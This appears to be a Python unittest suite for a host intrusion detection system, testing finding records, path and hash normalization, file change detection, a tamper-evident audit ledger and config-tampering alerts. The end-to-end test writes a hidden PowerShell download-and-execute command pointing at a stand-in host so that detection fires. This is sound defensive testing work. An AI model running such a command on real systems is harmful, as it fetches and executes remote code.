"""
Comprehensive test suite for Phase 1: Dependable Detection Foundation.

Covers:
1. Unified finding format (file, process, registry, behavior, integrity) with full metadata & evidence.
2. Normalization of paths, process details, hashes, and timestamps with visibility gap tracking.
3. File identity & integrity checking (SHA-256, size, timestamps, change detection between scans).
4. Tamper-evident append-only ledger with hash chaining and separately protected HMAC checkpoint.
5. Internal configuration, signatures, and baseline integrity monitoring with tamper findings.
6. Resource limits and error handling for large, malformed, and rapidly changing files.
7. End-to-end HIDS event pipeline integrity verification.
"""

import hashlib
import json
import os
import shutil
import tempfile
import time
import unittest

from finding import Finding, get_normalized_hostname, get_utc_iso_timestamp
from normalizer import (
    normalize_hash,
    normalize_path,
    normalize_process_details,
    normalize_timestamp,
)
from file_integrity import FileIntegrityManager, compute_file_identity
from tamper_evident_log import (
    AuditLedger,
    LedgerCompromisedError,
    canonical_json,
    dpapi_protect,
    dpapi_unprotect,
    apply_windows_acl,
)
from internal_integrity import InternalIntegrityMonitor
from resource_guard import RapidChangeGuard, safe_read_file, safe_yara_scan


class TestUnifiedFinding(unittest.TestCase):
    """Test unified finding format across file, process, registry, behavior, and integrity."""

    def test_required_fields_present(self):
        evidence_dict = {
            "path": "C:\\Windows\\System32\\cmd.exe",
            "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "size_bytes": 12345,
            "matched_rules": ["suspicious_executable"],
        }
        finding = Finding(
            source="file",
            message="Suspicious executable detected",
            severity="High",
            confidence=0.95,
            rule_or_detector_version="yara:suspicious_executable@1.0.0",
            response_status="quarantined",
            evidence=evidence_dict,
            data_availability={"file_read": "AVAILABLE", "sha256": "AVAILABLE"},
        )

        # Check required fields
        self.assertIsNotNone(finding.finding_id)
        self.assertTrue(len(finding.finding_id) >= 16)
        self.assertTrue(finding.timestamp.endswith("Z"))
        self.assertEqual(finding.host, get_normalized_hostname())
        self.assertEqual(finding.source, "file")
        self.assertEqual(finding.severity, "High")
        self.assertEqual(finding.confidence, 0.95)
        self.assertEqual(finding.rule_or_detector_version, "yara:suspicious_executable@1.0.0")
        self.assertEqual(finding.response_status, "quarantined")
        self.assertEqual(finding.evidence, evidence_dict)
        self.assertEqual(finding.data_availability["file_read"], "AVAILABLE")

    def test_all_detection_sources(self):
        sources = ["file", "process", "registry", "behavior", "integrity", "system"]
        for src in sources:
            finding = Finding(
                source=src,
                message=f"Test alert for {src}",
                severity="Critical",
                confidence=1.0,
                rule_or_detector_version=f"detector:{src}@1.0.0",
                response_status="detected_only",
                evidence={"source_test": src},
            )
            self.assertEqual(finding.source, src)
            self.assertEqual(finding.severity, "Critical")
            self.assertEqual(finding.confidence, 1.0)
            self.assertIn("source_test", finding.evidence)

    def test_backward_compatibility_interface(self):
        finding = Finding(
            source="process",
            message="Malicious process detected",
            severity="High",
            confidence=0.9,
            rule_or_detector_version="yara:suspicious_process@1.0.0",
            response_status="terminated",
            process_name="evil.exe",
            pid=4242,
            parent_pid=1000,
            process_path="C:\\evil.exe",
            command_line="evil.exe -w hidden",
            yara_rules=["suspicious_process"],
        )
        # Dict access emulation
        self.assertEqual(finding["process_name"], "evil.exe")
        self.assertEqual(finding["pid"], 4242)
        self.assertEqual(finding["parent_pid"], 1000)
        self.assertEqual(finding["action_taken"], "Terminated")
        self.assertEqual(finding["alert_type"], "Process")
        self.assertEqual(finding.get("process_path"), "C:\\evil.exe")

    def test_canonical_json_determinism(self):
        finding = Finding(
            source="file",
            message="Deterministic test",
            severity="Medium",
            confidence=0.8,
            evidence={"b": 2, "a": 1, "c": [3, 2, 1]},
        )
        json1 = finding.to_canonical_json()
        json2 = finding.to_canonical_json()
        self.assertEqual(json1, json2)
        # Verify keys are sorted
        self.assertTrue(json1.find('"confidence"') < json1.find('"evidence"'))


class TestDataNormalization(unittest.TestCase):
    """Test normalization of paths, process details, hashes, and timestamps."""

    def test_path_normalization(self):
        # Test environment variable expansion
        norm_path, avail = normalize_path("%TEMP%\\..\\test.txt")
        self.assertIsNotNone(norm_path)
        self.assertEqual(avail["file_path"], "AVAILABLE")
        self.assertNotIn("%TEMP%", norm_path)
        self.assertNotIn("..", norm_path)

        # Test empty path visibility gap
        empty_path, empty_avail = normalize_path("")
        self.assertIsNone(empty_path)
        self.assertEqual(empty_avail["file_path"], "UNAVAILABLE:EMPTY_OR_NONE")

    def test_hash_normalization(self):
        valid_sha = "  E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855  "
        norm_sha, status = normalize_hash(valid_sha, "sha256")
        self.assertEqual(norm_sha, valid_sha.strip().lower())
        self.assertEqual(status, "AVAILABLE")

        # Invalid length / format
        bad_sha, bad_status = normalize_hash("not_a_valid_hash", "sha256")
        self.assertIsNone(bad_sha)
        self.assertEqual(bad_status, "UNAVAILABLE:INVALID_SHA256_FORMAT")

        # Missing hash
        none_sha, none_status = normalize_hash(None, "sha256")
        self.assertIsNone(none_sha)
        self.assertEqual(none_status, "UNAVAILABLE:EMPTY_OR_NONE")

    def test_timestamp_normalization(self):
        # Epoch timestamp
        epoch = 1700000000.0
        iso_ts, status = normalize_timestamp(epoch)
        self.assertTrue(iso_ts.endswith("Z"))
        self.assertEqual(status, "AVAILABLE")

        # String timestamp
        raw_str = "2026-11-27 12:34:56"
        iso_str, str_status = normalize_timestamp(raw_str)
        self.assertTrue(iso_str.startswith("2026-11-27T12:34:56") and iso_str.endswith("Z"))
        self.assertEqual(str_status, "AVAILABLE")

    def test_process_details_normalization_and_gap_recording(self):
        # Non-existent PID should record explicit visibility gap, not silent None
        fake_pid = 99999999
        details = normalize_process_details(fake_pid)
        self.assertEqual(details["pid"], fake_pid)
        self.assertIn("UNAVAILABLE", details["data_availability"]["process"])

    def test_symlink_and_junction_resolution(self):
        """Path normalization properly resolves real filesystem targets."""
        test_dir = tempfile.mkdtemp()
        try:
            target_file = os.path.join(test_dir, "real_target.txt")
            with open(target_file, "w") as f:
                f.write("target")
            norm_target, _ = normalize_path(target_file)
            self.assertIsNotNone(norm_target)
            self.assertTrue(os.path.isabs(norm_target))

            symlink_file = os.path.join(test_dir, "link_to_target.txt")
            try:
                os.symlink(target_file, symlink_file)
                norm_sym, sym_avail = normalize_path(symlink_file)
                self.assertEqual(norm_sym.lower(), norm_target.lower())
                self.assertEqual(sym_avail.get("symlink_resolved"), "TRUE")
            except (OSError, NotImplementedError):
                pass  # Developer mode / symlink privileges not granted on some Windows configs
        finally:
            shutil.rmtree(test_dir, ignore_errors=True)


class TestFileIdentityAndIntegrity(unittest.TestCase):
    """Test SHA-256 calculation, size, timestamps, and change detection between scans."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.baseline_file = os.path.join(self.temp_dir, "test_file_baseline.json")
        self.manager = FileIntegrityManager(baseline_path=self.baseline_file)

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_file_identity_computation(self):
        test_file = os.path.join(self.temp_dir, "sample.txt")
        content = b"Hello, HIDS Detection Foundation!"
        with open(test_file, "wb") as f:
            f.write(content)

        identity = compute_file_identity(test_file)
        expected_sha = hashlib.sha256(content).hexdigest().lower()
        self.assertEqual(identity["sha256"], expected_sha)
        self.assertEqual(identity["size_bytes"], len(content))
        self.assertIsNotNone(identity["ctime_utc"])
        self.assertIsNotNone(identity["mtime_utc"])
        self.assertEqual(identity["data_availability"]["file_read"], "AVAILABLE")

    def test_change_detection_between_scans(self):
        test_file = os.path.join(self.temp_dir, "watched.exe")
        with open(test_file, "wb") as f:
            f.write(b"Version 1.0 Binary Data")

        # 1. Initial scan registers to baseline
        finding1, ident1 = self.manager.check_file_and_update(test_file, record_new=True)
        self.assertIsNone(finding1)
        self.assertIn(ident1["path"], self.manager.baseline)

        # 2. Modify content
        time.sleep(0.05)
        with open(test_file, "wb") as f:
            f.write(b"Version 2.0 Injected Payload")

        finding2, ident2 = self.manager.check_file_and_update(test_file)
        self.assertIsNotNone(finding2)
        self.assertEqual(finding2.source, "integrity")
        self.assertEqual(finding2.severity, "High")
        self.assertEqual(finding2.rule_or_detector_version, "integrity:file_content_hash_mismatch@1.0.0")
        self.assertEqual(finding2.evidence["expected_sha256"], ident1["sha256"])
        self.assertEqual(finding2.evidence["observed_sha256"], ident2["sha256"])

    def test_deleted_file_detection(self):
        test_file = os.path.join(self.temp_dir, "temporary.dll")
        with open(test_file, "wb") as f:
            f.write(b"Temporary DLL")

        self.manager.check_file_and_update(test_file, record_new=True)
        # Delete file
        os.remove(test_file)

        missing_findings = self.manager.check_missing_files(current_paths=set())
        self.assertEqual(len(missing_findings), 1)
        self.assertEqual(missing_findings[0].rule_or_detector_version, "integrity:baseline_file_deleted@1.0.0")
        self.assertEqual(missing_findings[0].severity, "High")

    def test_concurrent_modification_during_hashing(self):
        """Safe-read stability: detects when file is modified concurrently while hashing."""
        test_file = os.path.join(self.temp_dir, "changing.dat")
        with open(test_file, "wb") as f:
            f.write(b"Initial stable bytes")

        original_stat = os.stat
        call_count = [0]
        def unstable_stat(path, *args, **kwargs):
            res = original_stat(path, *args, **kwargs)
            if os.path.abspath(path) == os.path.abspath(test_file):
                call_count[0] += 1
                if call_count[0] >= 2:
                    import os as _os
                    return _os.stat_result((
                        res.st_mode, res.st_ino, res.st_dev, res.st_nlink,
                        res.st_uid, res.st_gid, res.st_size, res.st_atime,
                        res.st_mtime + 5.0, res.st_ctime
                    ))
            return res

        import file_integrity
        file_integrity.os.stat = unstable_stat
        try:
            ident = compute_file_identity(test_file, max_stability_retries=0)
            self.assertIsNone(ident["sha256"])
            self.assertEqual(ident["data_availability"]["file_read"], "UNAVAILABLE:MODIFIED_DURING_HASHING")
            self.assertEqual(ident["data_availability"]["sha256"], "UNAVAILABLE:MODIFIED_DURING_HASHING")
        finally:
            file_integrity.os.stat = original_stat


class TestTamperEvidentLog(unittest.TestCase):
    """Test append-only hash-chained ledger and separately protected HMAC checkpoint."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.ledger_path = os.path.join(self.temp_dir, "test_ledger.jsonl")
        self.checkpoint_path = os.path.join(self.temp_dir, "checkpoint", "checkpoint.json")
        self.key_path = os.path.join(self.temp_dir, "checkpoint", "test.key")
        self.ledger = AuditLedger(
            ledger_path=self.ledger_path,
            checkpoint_path=self.checkpoint_path,
            key_path=self.key_path,
        )

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_append_and_verify_clean_chain(self):
        for i in range(5):
            finding = Finding(
                source="file",
                message=f"Event {i}",
                severity="Low",
                confidence=0.8,
                rule_or_detector_version="detector:test@1.0.0",
                evidence={"index": i},
            )
            self.ledger.append_record("finding", finding)

        is_valid, errors = self.ledger.verify_integrity()
        self.assertTrue(is_valid, f"Verification failed: {errors}")
        self.assertEqual(len(errors), 0)
        self.assertEqual(self.ledger.last_sequence, 4)

    def test_record_tamper_detection(self):
        # Append 3 records
        for i in range(3):
            self.ledger.append_record("finding", {"count": i})

        # Tamper with record 1 in the ledger file
        lines = []
        with open(self.ledger_path, "r", encoding="utf-8") as f:
            for line in f:
                lines.append(json.loads(line.strip()))

        # Modify payload of record 1
        lines[1]["payload"]["count"] = 99999
        with open(self.ledger_path, "w", encoding="utf-8") as f:
            for rec in lines:
                f.write(json.dumps(rec) + "\n")

        is_valid, errors = self.ledger.verify_integrity()
        self.assertFalse(is_valid)
        self.assertTrue(any("tampering" in e.lower() or "broken" in e.lower() for e in errors))

    def test_rewritten_chain_fails_checkpoint_hmac(self):
        """
        Attacker rewrites both the ledger and checkpoint with forged recomputed hashes,
        but does NOT possess the separate HMAC secret key.
        """
        for i in range(3):
            self.ledger.append_record("finding", {"count": i})

        # Attacker modifies record 0, recomputes valid hash chain for the whole file
        with open(self.ledger_path, "r", encoding="utf-8") as f:
            lines = [json.loads(l.strip()) for l in f if l.strip()]

        lines[0]["payload"]["count"] = 777
        # Recompute hash chain
        from tamper_evident_log import compute_record_hash
        prev_h = "0" * 64
        for r in lines:
            r["prev_hash"] = prev_h
            payload_str = canonical_json(r["payload"])
            r["record_hash"] = compute_record_hash(r["sequence"], r["timestamp"], prev_h, r["record_type"], payload_str)
            prev_h = r["record_hash"]

        with open(self.ledger_path, "w", encoding="utf-8") as f:
            for r in lines:
                f.write(json.dumps(r) + "\n")

        # Attacker attempts to update checkpoint without the secret HMAC key
        attacker_checkpoint = {
            "checkpoint": {
                "sequence": lines[-1]["sequence"],
                "record_hash": lines[-1]["record_hash"],
                "prev_hash": lines[-1]["prev_hash"],
                "timestamp": lines[-1]["timestamp"],
                "record_count": len(lines),
            },
            "signature": "fake_attacker_signature_without_secret_key",
        }
        with open(self.checkpoint_path, "w", encoding="utf-8") as f:
            json.dump(attacker_checkpoint, f)

        is_valid, errors = self.ledger.verify_integrity()
        self.assertFalse(is_valid)
        self.assertTrue(any("forgery" in e.lower() or "signature" in e.lower() for e in errors))

    def test_recovery_fails_closed_on_tampered_ledger(self):
        """On startup, a tampered ledger must fail closed and refuse new appends."""
        for i in range(3):
            self.ledger.append_record("finding", {"count": i})

        # Tamper with record on disk
        with open(self.ledger_path, "r", encoding="utf-8") as f:
            lines = [json.loads(l.strip()) for l in f if l.strip()]
        lines[1]["payload"]["count"] = 88888
        with open(self.ledger_path, "w", encoding="utf-8") as f:
            for r in lines:
                f.write(json.dumps(r) + "\n")

        # New instance recovering from tampered ledger
        reloaded = AuditLedger(
            ledger_path=self.ledger_path,
            checkpoint_path=self.checkpoint_path,
            key_path=self.key_path,
        )
        self.assertTrue(reloaded.is_compromised)
        self.assertFalse(reloaded.is_operational())
        self.assertTrue(len(reloaded.compromise_errors) > 0)

        # Attempting append MUST raise LedgerCompromisedError
        with self.assertRaises(LedgerCompromisedError):
            reloaded.append_record("finding", {"should": "fail"})

    def test_windows_acl_and_dpapi_protection(self):
        """Test Windows DPAPI encryption at rest and strict DACL application."""
        test_secret = b"test_secret_entropy_256_bits_length!!"
        protected = dpapi_protect(test_secret)
        unprotected = dpapi_unprotect(protected)
        self.assertEqual(unprotected, test_secret)

        # Test ACL on test file
        test_file = os.path.join(self.temp_dir, "acl_test.dat")
        with open(test_file, "wb") as f:
            f.write(b"sensitive")
        # Should execute without crashing (applies Windows ACL if win32security available)
        acl_result = apply_windows_acl(test_file)
        self.assertIsInstance(acl_result, bool)


class TestInternalIntegrityMonitor(unittest.TestCase):
    """Test checking that configuration, signatures, and baseline files have not changed unexpectedly."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.config_file = os.path.join(self.temp_dir, "config.ini")
        self.signatures_file = os.path.join(self.temp_dir, "signatures.py")
        self.baseline_file = os.path.join(self.temp_dir, "hids_baseline.json")
        self.file_baseline = os.path.join(self.temp_dir, "hids_file_baseline.json")
        self.seal_file = os.path.join(self.temp_dir, "internal_seal.json")
        self.signing_key = b"test_key_for_internal_seal_32_bytes!!"

        with open(self.config_file, "w") as f:
            f.write("[MONITORING]\nfilesystem=true\n")
        with open(self.signatures_file, "w") as f:
            f.write("# Authoritative Signatures v1.0\n")
        with open(self.baseline_file, "w") as f:
            f.write('{"process_tree": {}}\n')
        with open(self.file_baseline, "w") as f:
            f.write('{"files": {}}\n')

        self.monitor = InternalIntegrityMonitor(
            critical_files=[self.config_file, self.signatures_file, self.baseline_file, self.file_baseline],
            seal_path=self.seal_file,
            auto_seal_if_missing=False,
            signing_key=self.signing_key,
        )
        self.monitor.provision_seal()

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_unmodified_passes_clean(self):
        findings = self.monitor.check_internal_integrity()
        self.assertEqual(len(findings), 0)

    def test_missing_seal_fails_closed_without_resealing(self):
        os.remove(self.seal_file)
        unsealed_monitor = InternalIntegrityMonitor(
            critical_files=[self.config_file],
            seal_path=self.seal_file,
            auto_seal_if_missing=False,
            signing_key=self.signing_key,
        )
        self.assertFalse(unsealed_monitor.is_sealed)
        self.assertFalse(os.path.exists(self.seal_file))
        findings = unsealed_monitor.check_internal_integrity()
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_or_detector_version, "integrity:missing_internal_seal@1.0.0")

    def test_seal_tamper_signature_verification(self):
        # Tamper with internal_seal.json directly
        with open(self.seal_file, "r") as f:
            data = json.load(f)
        data["components"][self.config_file]["sha256"] = "forged_hash_without_valid_hmac"
        with open(self.seal_file, "w") as f:
            json.dump(data, f)

        tampered_monitor = InternalIntegrityMonitor(
            critical_files=[self.config_file],
            seal_path=self.seal_file,
            auto_seal_if_missing=False,
            signing_key=self.signing_key,
        )
        self.assertTrue(tampered_monitor.seal_tampered)
        findings = tampered_monitor.check_internal_integrity()
        self.assertTrue(any(f.rule_or_detector_version == "integrity:seal_tampering@1.0.0" for f in findings))

    def test_file_baseline_covered_by_internal_seal(self):
        # Modify hids_file_baseline.json out of band
        with open(self.file_baseline, "w") as f:
            f.write('{"files": {"forged": "entry"}}\n')

        findings = self.monitor.check_internal_integrity()
        self.assertTrue(any("hids_file_baseline.json" in f.evidence.get("component", "") for f in findings))

    def test_config_modification_detected(self):
        # Attacker disables filesystem monitoring
        with open(self.config_file, "w") as f:
            f.write("[MONITORING]\nfilesystem=false\n")

        findings = self.monitor.check_internal_integrity()
        self.assertEqual(len(findings), 1)
        finding = findings[0]
        self.assertEqual(finding.severity, "Critical")
        self.assertEqual(finding.rule_or_detector_version, "integrity:config_tampering@1.0.0")
        self.assertEqual(finding.evidence["component"], "config.ini")
        self.assertNotEqual(finding.evidence["expected_sha256"], finding.evidence["observed_sha256"])

    def test_signatures_modification_detected(self):
        # Attacker comments out malicious signatures
        with open(self.signatures_file, "w") as f:
            f.write("# Neutralized Signatures\n")

        findings = self.monitor.check_internal_integrity()
        self.assertEqual(len(findings), 1)
        finding = findings[0]
        self.assertEqual(finding.severity, "Critical")
        self.assertEqual(finding.rule_or_detector_version, "integrity:signature_tampering@1.0.0")

    def test_missing_critical_file_detected(self):
        os.remove(self.baseline_file)
        findings = self.monitor.check_internal_integrity()
        self.assertEqual(len(findings), 1)
        finding = findings[0]
        self.assertEqual(finding.severity, "Critical")
        self.assertEqual(finding.rule_or_detector_version, "integrity:missing_internal_component@1.0.0")


class TestResourceLimitsAndErrorHandling(unittest.TestCase):
    """Test resource limits and safe file processing for large, malformed, or rapidly changing files."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_large_file_size_limit(self):
        oversized_file = os.path.join(self.temp_dir, "large_file.dat")
        limit = 1024 * 1024  # 1 MB limit for test
        with open(oversized_file, "wb") as f:
            f.write(b"X" * (limit + 5000))

        content, status, avail = safe_read_file(oversized_file, max_bytes=limit)
        self.assertIsNone(content)
        self.assertEqual(status, "UNAVAILABLE:EXCEEDS_SIZE_LIMIT")
        self.assertIn("EXCEEDS_SIZE_LIMIT", avail["file_read"])

    def test_rapidly_changing_file_guard(self):
        guard = RapidChangeGuard(debounce_seconds=0.5, burst_threshold=3, burst_window_seconds=1.0)
        target = os.path.join(self.temp_dir, "rapid.log")

        # First scan should proceed
        throttle1, _ = guard.should_throttle(target)
        self.assertFalse(throttle1)

        # Immediate second scan should be debounced
        throttle2, reason2 = guard.should_throttle(target)
        self.assertTrue(throttle2)
        self.assertIn("DEBOUNCED", reason2)

        # Burst calls
        for _ in range(5):
            guard.should_throttle(target)
        burst_throttle, burst_reason = guard.should_throttle(target)
        self.assertTrue(burst_throttle)
        self.assertIn("BURST", burst_reason)

    def test_malformed_nonexistent_file_safe_handling(self):
        nonexistent = os.path.join(self.temp_dir, "ghost_file.bin")
        content, status, avail = safe_read_file(nonexistent)
        self.assertIsNone(content)
        self.assertEqual(status, "UNAVAILABLE:FILE_NOT_FOUND")
        self.assertEqual(avail["file_read"], "UNAVAILABLE:FILE_NOT_FOUND")


class TestHidsPipelineIntegration(unittest.TestCase):
    """Test end-to-end event pipeline in HIDS with integrity checks and evidence attached."""

    def test_end_to_end_file_detection_and_ledger_audit(self):
        from hids import HIDS
        system = HIDS()

        # Check internal integrity was verified at init
        self.assertTrue(len(system.internal_integrity.sealed_state) >= 2)

        # Create a test suspicious file in a monitored directory
        os.makedirs("test_area", exist_ok=True)
        test_file = os.path.join("test_area", "test_detection.ps1")
        with open(test_file, "w", encoding="utf-8") as f:
            f.write("powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid')\"")

        try:
            # Analyze file directly
            matches = system.analyze_file(test_file, "created")
            self.assertTrue(len(matches) > 0)

            # Find the alert in suspicious activities
            self.assertTrue(len(system.suspicious_activities) > 0)
            latest = system.suspicious_activities[-1]
            self.assertIsInstance(latest, Finding)

            # Verify Phase 1 Finding Contract
            self.assertIsNotNone(latest.finding_id)
            self.assertTrue(latest.timestamp.endswith("Z"))
            self.assertEqual(latest.host, get_normalized_hostname())
            self.assertEqual(latest.source, "file")
            self.assertIn("path", latest.evidence)
            self.assertIn("sha256", latest.evidence)
            self.assertIn("matched_yara_rules", latest.evidence)
            self.assertTrue(latest.rule_or_detector_version.startswith("yara:"))
            self.assertTrue(latest.confidence >= 0.8)
            self.assertIn(latest.severity, ["High", "Critical"])
            self.assertIn(latest.response_status, ["detected_only", "quarantined"])

            # Verify audit ledger has hash-chained this finding
            is_valid, errors = system.audit_ledger.verify_integrity()
            self.assertTrue(is_valid, f"Ledger verification failed: {errors}")
            self.assertTrue(system.audit_ledger.last_sequence >= 0)

            # Check status API structure
            status = system.get_status()
            self.assertTrue(status["components"]["audit_ledger_valid"])
            self.assertTrue(status["components"]["ledger_records"] > 0)
        finally:
            if os.path.exists(test_file):
                try:
                    os.remove(test_file)
                except OSError:
                    pass


if __name__ == "__main__":
    unittest.main()
